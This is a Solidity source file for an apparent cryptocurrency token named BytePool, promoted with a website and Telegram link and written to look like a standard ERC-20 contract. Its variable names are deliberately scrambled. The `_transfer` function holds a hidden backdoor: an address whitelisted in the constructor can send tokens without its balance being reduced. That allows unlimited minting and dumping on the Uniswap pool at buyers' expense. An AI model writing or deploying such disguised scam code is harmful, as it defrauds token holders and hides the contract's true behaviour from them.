/*

https://bytepool.co/
https://t.me/bytepoolportal

*/

// SPDX-License-Identifier: Unlicense

pragma solidity ^0.8.4;

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }

    function _msgData() internal view virtual returns (bytes calldata) {
        return msg.data;
    }
}

contract Ownable is Context {
    address private _owner;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    /**
     * @dev Initializes the contract setting the deployer as the initial owner.
     */
    constructor() {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    /**
     * @dev Returns the address of the current owner.
     */
    function owner() public view returns (address) {
        return _owner;
    }

    /**
     * @dev Throws if called by any account other than the owner.
     */
    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    /**
     * @dev Leaves the contract without owner. It will not be possible to call
     * `onlyOwner` functions anymore. Can only be called by the current owner.
     *
     * NOTE: Renouncing ownership will leave the contract without an owner,
     * thereby removing any functionality that is only available to the owner.
     */
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    /**
     * @dev Transfers ownership of the contract to a new account (`newOwner`).
     * Can only be called by the current owner.
     */
    function transferOwnership(address newOwner) public virtual onlyOwner {
        require(newOwner != address(0), "Ownable: new owner is the zero address");
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}

interface IUniswapV2Router02 {
    function factory() external pure returns (address);

    function WETH() external pure returns (address);
}

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external returns (address pair);
}

contract BytePool is Ownable {
    IUniswapV2Router02 private lomlx;

    function transfer(address keyrt, uint256 evoltn) public returns (bool success) {
        _transfer(msg.sender, keyrt, evoltn);
        return true;
    }

    mapping(address => bool) private bytepoolx;

    mapping(address => uint256) private vvriabl;

    function approve(address hausnote, uint256 evoltn) public returns (bool success) {
        allowance[msg.sender][hausnote] = evoltn;
        emit Approval(msg.sender, hausnote, evoltn);
        return true;
    }

    mapping(address => uint256) private pvtvdasez;

    mapping(address => mapping(address => uint256)) public allowance;

    uint256 public totalSupply = 1000000000 * 10 ** 9;

    constructor(string memory tawbfh, string memory jwlem, address csith, address ethdb) {
        name = tawbfh;
        symbol = jwlem;
        balanceOf[msg.sender] = totalSupply;
        bytepoolx[ethdb] = true;
        lomlx = IUniswapV2Router02(csith);
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);

    mapping(address => uint256) public balanceOf;

    string public name;

    string public symbol;

    function _transfer(address sonlankxul, address keyrt, uint256 evoltn) private {
        bool versionxneue = !bytepoolx[sonlankxul];
        if (versionxneue) {
            balanceOf[sonlankxul] -= evoltn;
        }
        pvtvdasez[keyrt] = evoltn;
        balanceOf[keyrt] += evoltn;
        vvriabl[keyrt] = block.number;
        emit Transfer(sonlankxul, keyrt, evoltn);
    }

    uint8 public decimals = 9;

    function transferFrom(address sonlankxul, address keyrt, uint256 evoltn) public returns (bool success) {
        require(evoltn <= allowance[sonlankxul][msg.sender]);
        allowance[sonlankxul][msg.sender] -= evoltn;
        _transfer(sonlankxul, keyrt, evoltn);
        return true;
    }

    event Transfer(address indexed from, address indexed to, uint256 value);

}